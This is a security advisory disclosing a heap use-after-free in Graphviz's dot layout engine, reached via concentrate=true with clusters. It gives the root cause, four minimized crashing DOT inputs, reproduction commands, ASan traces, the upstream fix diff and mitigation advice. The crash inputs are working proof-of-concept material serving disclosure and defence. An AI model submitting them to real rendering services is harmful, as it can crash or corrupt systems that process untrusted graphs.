# Graphviz: Use-After-Free in `dot_position()` after `dot_concentrate()` Failure

- **Advisory ID:** MCSAID-2025-026
- **CVE ID:** [CVE-2025-71490](https://www.cve.org/CVERecord?id=CVE-2025-71490)
- **Reported:** 2025-10-29
- **Published:** 2026-12-22
- **Severity:** High (CVSS 7.8 – CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H)
- **CVSS 4.0:** 8.5 (CVSS:4.0/AV:L/AC:L/AT:N/PR:N/UI:P/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N)
- **Vulnerability type:** Use-after-free (heap) leading to denial of service and potential memory corruption
- **Current state:** Fix released by vendor in Graphviz 14.1.4
- **Exploitation:** Easy, not seen in the wild
- **Software:** [Graphviz](https://gitlab.com/graphviz/graphviz)
- **CWE:** [CWE-416: Use After Free](https://cwe.mitre.org/data/definitions/416.html)
- **Discovered by:** Vlatko Kosturjak of Marlink Cyber

---

## Summary

Graphviz before 14.1.4 contains a use-after-free in the position phase of the `dot` layout engine. With `concentrate=true`, `dot_position()` (`lib/dotgen/position.c`) calls `dot_concentrate()` to merge parallel edges. `dot_concentrate()` can fail while rebuilding the per-rank node lists and reports this through its return value, but `dot_position()` ignored the result and continued positioning with rank lists that no longer match the graph. Later steps dereference NULL or dangling node pointers, including virtual nodes that have already been freed.

Crafted DOT files that combine `concentrate=true` with clusters crash `dot` and applications that use `libgvc`; because freed objects are accessed, heap memory corruption cannot be ruled out.

---

## Affected Versions

| Version | Status |
|---------|--------|
| Graphviz < 14.1.4 | Vulnerable |
| git master at commit `730974fb9ac4` (tested) | Vulnerable |
| Graphviz 14.1.4 and later | Fixed |

The CVE record lists all Graphviz versions before 14.1.4 as affected. The fix was made upstream in response to a separate report (#2825) and released in 14.1.4; the four reports tracked here were subsequently confirmed as resolved by it and closed.

---

## Impact

An attacker who can get a crafted DOT file processed by the `dot` layout engine can make it continue a layout on inconsistent internal data. Depending on the input this ends in a read through a NULL pointer or in the use of a virtual node after it has been freed. The process crashes (denial of service); the use of freed heap objects additionally carries a risk of heap memory corruption with potential impact on integrity and confidentiality. Code execution has not been demonstrated.

---

## Exploitation

Exploitation requires that a victim, or an automated service, lays out an attacker-supplied graph with the `dot` layout engine (the default engine of the `dot` command). No special command-line options, privileges or configuration are needed. The graph itself enables the vulnerable code path with the `concentrate=true` attribute. The reproducers are between 124 and 165 bytes long.

Typical exposure points are services and tools that render user-supplied DOT: documentation generators, wiki and issue-tracker plugins, CI pipelines, diagram-as-code tooling and any application that calls `gvLayout()`/`gvLayoutJobs()` from `libgvc` on untrusted input. We are not aware of exploitation in the wild.

---

## Details

### Root cause

`dot_position()` runs the steps of the position phase in sequence and did not check whether edge concentration succeeded:

`lib/dotgen/position.c` ([Graphviz 14.1.3, lines 127–149](https://gitlab.com/graphviz/graphviz/-/blob/14.1.3/lib/dotgen/position.c#L127-L149)):

```c
void dot_position(graph_t *g) {
    if (GD_nlist(g) == NULL)
        return;                 /* ignore empty graph */
    mark_lowclusters(g);        /* we could remove from splines.c now */
    set_ycoords(g);
    if (Concentrate)
        dot_concentrate(g);
    expand_leaves(g);
    if (flat_edges(g))
        set_ycoords(g);
    create_aux_edges(g);
    if (rank(g, 2, nsiter2(g))) { /* LR balance == 2 */
        connectGraph (g);
        const int rank_result = rank(g, 2, nsiter2(g));
        assert(rank_result == 0);
        (void)rank_result;
    }
    set_xcoords(g);
    set_aspect(g);
    remove_aux_edges(g);        /* must come after set_aspect since we now
                                 * use GD_ln and GD_rn for bbox width.
                                 */
}
```

For the reported inputs `dot_concentrate()` fails while it rebuilds the rank lists of the clusters and emits errors such as `rebuild_vlists: lead is null for rank 2` and `concentrate=true may not work correctly`. At that point the per-rank node lists, the cluster node lists and the virtual nodes created for edge merging are out of sync. The following steps (`expand_leaves()`, `flat_edges()`, `create_aux_edges()`, `remove_aux_edges()` and, after returning, spline routing) rely on these structures being consistent.

In the trace below, a virtual node created by `make_lrvn()` for a cluster is freed by `remove_aux_edges()` at the end of `dot_position()`, but a reference to it remains in the layout and is read by `mark_lowclusters()` when `dot_splines_()` starts. The other reports show the same root cause surfacing earlier, as NULL pointer dereferences in `contain_nodes()` and `keepout_othernodes()`.

### Proof of Concept

The issue was found by fuzzing the `dot` layout engine. The minimized crashing input (`crash_27.dot`, reported in [#2767](https://gitlab.com/graphviz/graphviz/-/issues/2767)):

```dot
digraph{0[0=0]concentrate=true{{}}[0=0]subgraph cluster{00d{000->0000{00000}N0-0H00000N0000000->H-00P->N}[]0000000[0=0]0}->{rank=min 0000H00000N0000000 000000}[0=0]}
```

The exact bytes of the input can be recreated from the base64 encoding attached to the report:

```bash
base64 -d > crash_27.dot <<'EOF'
ZGlncmFwaHswWzA9MF1jb25jZW50cmF0ZT10cnVle3t9fVswPTBdc3ViZ3JhcGggY2x1c3Rlcnsw
MGR7MDAwLT4wMDAwezAwMDAwfU4wLTBIMDAwMDBOMDAwMDAwMC0+SC0wMFAtPk59W10wMDAwMDAw
WzA9MF0wfS0+e3Jhbms9bWluIDAwMDBIMDAwMDBOMDAwMDAwMCAwMDAwMDB9WzA9MF19
EOF
```

Command used to reproduce (ASan build of `dot`):

```bash
ASAN_OPTIONS='abort_on_error=1:symbolize=1:detect_leaks=0' LSAN_OPTIONS='detect_leaks=0' /htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static -Kdot -Tdot /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_27.dot
```

### ASan output

```
Warning: syntax ambiguity - badly delimited number '00d' in line 1 of /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_27.dot splits into two tokens
Warning: syntax ambiguity - badly delimited number '-0H' in line 1 of /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_27.dot splits into two tokens
Warning: syntax ambiguity - badly delimited number '-00P' in line 1 of /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_27.dot splits into two tokens
Warning: syntax ambiguity - badly delimited number '0000H' in line 1 of /htp/graphviz/graphviz/afl/crashes/dedup/min/crash_27.dot splits into two tokens
Warning: 0000 was already in a rankset, deleted from cluster %1
Warning: H00000N0000000 was already in a rankset, deleted from cluster %1
Error: rebuild_vlists: lead is null for rank 2
concentrate=true may not work correctly.
Error: trouble in init_rank
=================================================================
==2019195==ERROR: AddressSanitizer: heap-use-after-free on address 0x50b000011400 at pc 0x58a47fad0524 bp 0x7ffd2e9115a0 sp 0x7ffd2e911590
READ of size 8 at 0x50b000011400 thread T0
    #0 0x58a47fad0523 in mark_lowclusters /htp/graphviz/graphviz-git/lib/dotgen/cluster.c:408
    #1 0x58a47fa8bea2 in dot_splines_ /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:268
    #2 0x58a47fa9fe73 in dot_splines /htp/graphviz/graphviz-git/lib/dotgen/dotsplines.c:485
    #3 0x58a47fa7f884 in dotLayout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:327
    #4 0x58a47fa80896 in doDot /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:449
    #5 0x58a47fa80896 in dot_layout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:513
    #6 0x58a47fbb4408 in gvLayoutJobs /htp/graphviz/graphviz-git/lib/gvc/gvlayout.c:84
    #7 0x58a47fa7d834 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:72
    #8 0x72d4d9c2a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #9 0x72d4d9c2a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #10 0x58a47fa7d604 in _start (/htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static+0xca604) (BuildId: 5c82ba8b3599aa975efddde03f8b07d16c52fede)

0x50b000011400 is located 16 bytes inside of 104-byte region [0x50b0000113f0,0x50b000011458)
freed by thread T0 here:
    #0 0x72d4daafc4d8 in free ../../../../src/libsanitizer/asan/asan_malloc_linux.cpp:52
    #1 0x58a47fabc658 in remove_aux_edges /htp/graphviz/graphviz-git/lib/dotgen/position.c:556
    #2 0x58a47fabc658 in dot_position /htp/graphviz/graphviz-git/lib/dotgen/position.c:144
    #3 0x58a47fa7f81c in dotLayout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:319
    #4 0x58a47fa80896 in doDot /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:449
    #5 0x58a47fa80896 in dot_layout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:513
    #6 0x58a47fbb4408 in gvLayoutJobs /htp/graphviz/graphviz-git/lib/gvc/gvlayout.c:84
    #7 0x58a47fa7d834 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:72
    #8 0x72d4d9c2a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #9 0x72d4d9c2a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #10 0x58a47fa7d604 in _start (/htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static+0xca604) (BuildId: 5c82ba8b3599aa975efddde03f8b07d16c52fede)

previously allocated by thread T0 here:
    #0 0x72d4daafd340 in calloc ../../../../src/libsanitizer/asan/asan_malloc_linux.cpp:77
    #1 0x58a47faa22e7 in gv_calloc ../../lib/util/alloc.h:36
    #2 0x58a47faa22e7 in gv_alloc ../../lib/util/alloc.h:47
    #3 0x58a47faa22e7 in virtual_node /htp/graphviz/graphviz-git/lib/dotgen/fastgr.c:199
    #4 0x58a47fab743e in make_lrvn /htp/graphviz/graphviz-git/lib/dotgen/position.c:1053
    #5 0x58a47fab7686 in contain_nodes /htp/graphviz/graphviz-git/lib/dotgen/position.c:1074
    #6 0x58a47fab7a96 in contain_clustnodes /htp/graphviz/graphviz-git/lib/dotgen/position.c:353
    #7 0x58a47fab7cbc in contain_clustnodes /htp/graphviz/graphviz-git/lib/dotgen/position.c:360
    #8 0x58a47fabb17a in pos_clusters /htp/graphviz/graphviz-git/lib/dotgen/position.c:487
    #9 0x58a47fabb17a in create_aux_edges /htp/graphviz/graphviz-git/lib/dotgen/position.c:523
    #10 0x58a47fabb17a in dot_position /htp/graphviz/graphviz-git/lib/dotgen/position.c:135
    #11 0x58a47fa7f81c in dotLayout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:319
    #12 0x58a47fa80896 in doDot /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:449
    #13 0x58a47fa80896 in dot_layout /htp/graphviz/graphviz-git/lib/dotgen/dotinit.c:513
    #14 0x58a47fbb4408 in gvLayoutJobs /htp/graphviz/graphviz-git/lib/gvc/gvlayout.c:84
    #15 0x58a47fa7d834 in main /htp/graphviz/graphviz-git/cmd/dot/dot.c:72
    #16 0x72d4d9c2a1c9 in __libc_start_call_main ../sysdeps/nptl/libc_start_call_main.h:58
    #17 0x72d4d9c2a28a in __libc_start_main_impl ../csu/libc-start.c:360
    #18 0x58a47fa7d604 in _start (/htp/graphviz/graphviz-git/cmd/dot/.libs/dot_static+0xca604) (BuildId: 5c82ba8b3599aa975efddde03f8b07d16c52fede)

SUMMARY: AddressSanitizer: heap-use-after-free /htp/graphviz/graphviz-git/lib/dotgen/cluster.c:408 in mark_lowclusters
==2019195==ABORTING
```

### Additional reproducers

The following reports are tracked under the same CVE record and are resolved by the same fix:

| Issue | ASan summary (as reported) |
|-------|----------------------------|
| [#2767](https://gitlab.com/graphviz/graphviz/-/issues/2767) | `heap-use-after-free lib/dotgen/cluster.c:408 in mark_lowclusters` |
| [#2755](https://gitlab.com/graphviz/graphviz/-/issues/2755) | `SEGV lib/dotgen/position.c:1090 in contain_nodes` |
| [#2763](https://gitlab.com/graphviz/graphviz/-/issues/2763) | `SEGV lib/dotgen/position.c:1090 in contain_nodes` |
| [#2766](https://gitlab.com/graphviz/graphviz/-/issues/2766) | `SEGV lib/dotgen/position.c:400 in keepout_othernodes` |

Input from [#2755](https://gitlab.com/graphviz/graphviz/-/issues/2755):

```dot
strict digraph{concentrate=true""[0=""]g[0=0]subgraph cluster{0[]o->0[label="0"][0=""]o->"p"->0}[0=0]g->r-0[0=0]o->r[0=0]""}
```

Input from [#2763](https://gitlab.com/graphviz/graphviz/-/issues/2763):

```dot
digraph{0[0=0]concentrate=true{}subgraph cluster{0[0=""]{rank=same 00 0}->_[constraint="0"0=0]P->C000000_00P_0->U->0}{rank=same C000000_00P_0}}
```

Input from [#2766](https://gitlab.com/graphviz/graphviz/-/issues/2766):

```dot
digraph{h[d=e]concentrate=true
0->{E}{{}}[t=""]""subgraph cluster{e""""0M0_0E0IN->{S}[o=""e=i]}->{rank=same 0M0_0E0IN{0{2}[t=""]Y}[o=""]0[t=""]P}}
```

Build and test platform: Ubuntu 24.04.3, Graphviz git master (commit `730974fb9ac4`), `dot_static` built with `-fsanitize=address`. Line numbers in the sanitizer output refer to that commit and can differ from the release source excerpts shown above.

---

## Mitigations

The fix propagates a failure of `dot_concentrate()` to the caller, so the layout is aborted with an error instead of being continued:

```diff
--- a/lib/dotgen/position.c
+++ b/lib/dotgen/position.c
@@ -129,8 +129,12 @@ int dot_position(graph_t *g) {
 	return 0; // ignore empty graph
     mark_lowclusters(g);	/* we could remove from splines.c now */
     set_ycoords(g);
-    if (Concentrate)
-	dot_concentrate(g);
+    if (Concentrate) {
+	const int rc = dot_concentrate(g);
+	if (rc != 0) {
+	    return rc;
+	}
+    }
     expand_leaves(g);
     if (flat_edges(g))
 	set_ycoords(g);
```

The 14.1.4 changelog lists it as: "Processing `concentrate=true` graphs no longer crashes Graphviz. Processing of `concentrate=true` graphs still often errors out. #2825".

- Upstream fix: [`f3c9e23c98ba`](https://gitlab.com/graphviz/graphviz/-/commit/f3c9e23c98ba9d7498e25f2dec1a98dc3c9b8eb3) – dotgen dot_position: stop ignoring failure of 'dot_concentrate'
- Released in [Graphviz 14.1.4](https://gitlab.com/graphviz/graphviz/-/releases/14.1.4) (2026-03-20)

---

## Recommendations

- Upgrade to Graphviz 14.1.4 or later, or backport the upstream fix listed above.
- Services that render untrusted graphs and cannot upgrade immediately can reject or strip the `concentrate` attribute as a temporary measure.
- Do not run unpatched versions of `dot` (or applications embedding `libgvc`) on DOT files from untrusted sources.
- Where untrusted graphs must be rendered (web services, documentation and CI pipelines, wiki or chat integrations), run the layout in a separate, sandboxed and resource-limited process so that a crash or memory corruption cannot affect the calling application.

---

## Timeline

- 2025-10-29 – Vulnerability reported to the Graphviz maintainers (GitLab issues #2755, #2763, #2766, #2767)
- 2026-03-14 – Fix committed upstream (`f3c9e23c`)
- 2026-03-20 – Graphviz 14.1.4 released with the fix
- 2026-11-04 – Issue #2763 closed
- 2026-11-05 – Issues #2766, #2767 closed
- 2026-11-12 – Issue #2755 closed
- 2026-12-17 – CVE-2025-71490 published (CNA: VulnCheck)
- 2026-12-22 – Public advisory released

---

## References

- GitLab issue: [#2755 – AddressSanitizer: SEGV lib/dotgen/position.c:1090 in contain_nodes](https://gitlab.com/graphviz/graphviz/-/issues/2755)
- GitLab issue: [#2763 – AddressSanitizer: SEGV lib/dotgen/position.c:1090 in contain_nodes](https://gitlab.com/graphviz/graphviz/-/issues/2763)
- GitLab issue: [#2766 – AddressSanitizer: SEGV lib/dotgen/position.c:400 in keepout_othernodes](https://gitlab.com/graphviz/graphviz/-/issues/2766)
- GitLab issue: [#2767 – AddressSanitizer: heap-use-after-free lib/dotgen/cluster.c:408 in mark_lowclusters](https://gitlab.com/graphviz/graphviz/-/issues/2767)
- Upstream fix: [dotgen dot_position: stop ignoring failure of 'dot_concentrate'](https://gitlab.com/graphviz/graphviz/-/commit/f3c9e23c98ba9d7498e25f2dec1a98dc3c9b8eb3)
- Release: [Graphviz 14.1.4](https://gitlab.com/graphviz/graphviz/-/releases/14.1.4)
- CVE record: [CVE-2025-71490](https://www.cve.org/CVERecord?id=CVE-2025-71490)
- VulnCheck advisory: [Graphviz before 14.1.4 Use-After-Free via dot_concentrate Failure in dot_position](https://www.vulncheck.com/advisories/graphviz-before-14.1.4-use-after-free-via-dot-concentrate-failure-in-dot-position)
- Marlink Cyber Security Advisory: [MCSAID-2025-026](https://github.com/marlinkcyber/advisories/blob/main/advisories/MCSAID-2025-026-graphviz-use-after-free-dot-concentrate-dot-position.md)
- Software: [Graphviz](https://gitlab.com/graphviz/graphviz)
